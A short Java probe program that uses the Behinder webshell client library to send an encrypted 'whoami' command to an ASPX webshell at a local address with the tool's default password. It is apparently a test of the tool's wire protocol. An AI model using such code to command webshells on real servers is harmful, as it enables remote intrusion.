import net.rebeyond.behinder.core.ShellService;
import org.json.JSONObject;

/** 探测原生 aspx 通道（legacy, transProtocolId=-1）：能不能构造加密请求 */
public class WireAspx1 {
    public static void main(String[] a) throws Exception {
        JSONObject sh = new JSONObject();
        sh.put("url", "http://127.0.0.1:9/x.aspx");
        sh.put("type", "aspx");
        sh.put("password", "rebeyond");
        sh.put("transProtocolId", a.length > 0 ? Integer.parseInt(a[0]) : -1);
        sh.put("id", 0);
        sh.put("headers", "");
        ShellService svc = new ShellService(sh);
        try {
            JSONObject r = svc.runCmd("whoami", "C:/");
            System.out.println("[runCmd] " + r);
        } catch (Throwable t) {
            Throwable c = t;
            while (c.getCause() != null) c = c.getCause();
            System.out.println("[runCmd] ERR " + t.getClass().getSimpleName() + ": " + t.getMessage());
            System.out.println("   root: " + c.getClass().getName() + " " + c.getMessage());
        }
    }
}
